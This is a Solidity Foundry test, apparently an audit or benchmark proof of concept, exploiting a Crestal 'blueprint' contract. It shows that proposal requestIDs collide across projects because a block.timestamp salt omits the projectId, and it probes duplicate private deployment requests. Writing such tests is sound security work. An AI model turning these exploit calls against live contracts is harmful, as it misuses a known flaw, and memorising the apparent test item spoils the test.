// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("cond_specific_timing", 1);

        address attacker = makeAddr("attacker");
        string memory param = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ";
        string memory prop = "cHJvcG9zYWwtYmFzZTY0";

        // ---- L06 attempt: two private deployment requests, same block, same user/project ----
        bytes32 pPriv = bytes32("privProj");
        vm.startPrank(attacker);
        bytes32 r1 = blueprint.createProjectIDAndPrivateDeploymentRequest(pPriv, prop, workerAddress, "https://a.crestal.network");
        bool secondOk;
        bytes32 r2;
        try blueprint.createProjectIDAndPrivateDeploymentRequest(pPriv, prop, workerAddress, "https://b.crestal.network") returns (bytes32 x) {
            secondOk = true;
            r2 = x;
        } catch {}
        vm.stopPrank();

        if (secondOk && r2 == r1) {
            emit log_named_string("broken_invariant", "private deployment requestID overwritten in same block");
        } else {
            emit log_named_string("note", "private deployment duplicate projectId guarded (reverts)");
        }

        // ---- Real timestamp-salt flaw: proposalRequest requestID omits projectId ----
        bytes32 p1 = bytes32("proj1");
        bytes32 p2 = bytes32("proj2");
        vm.startPrank(attacker);
        bytes32 id1 = blueprint.createProjectIDAndProposalRequest(p1, param, "https://a.crestal.network");
        bytes32 id2 = blueprint.createProjectIDAndProposalRequest(p2, param, "https://b.crestal.network");
        vm.stopPrank();

        // both projects now share the exact same onchain requestID
        assertTrue(id1 == id2, "expected same-block requestID collision");
        (, bytes32 pp1,) = blueprint.getProjectInfo(p1);
        (, bytes32 pp2,) = blueprint.getProjectInfo(p2);
        assertTrue(pp1 == id1 && pp2 == id1, "both projects store identical requestID");

        emit log_named_string("broken_invariant", "two distinct projects share identical proposal requestID (block.timestamp salt omits projectId)");
        _impact("funds_at_risk", 0);
    }
}
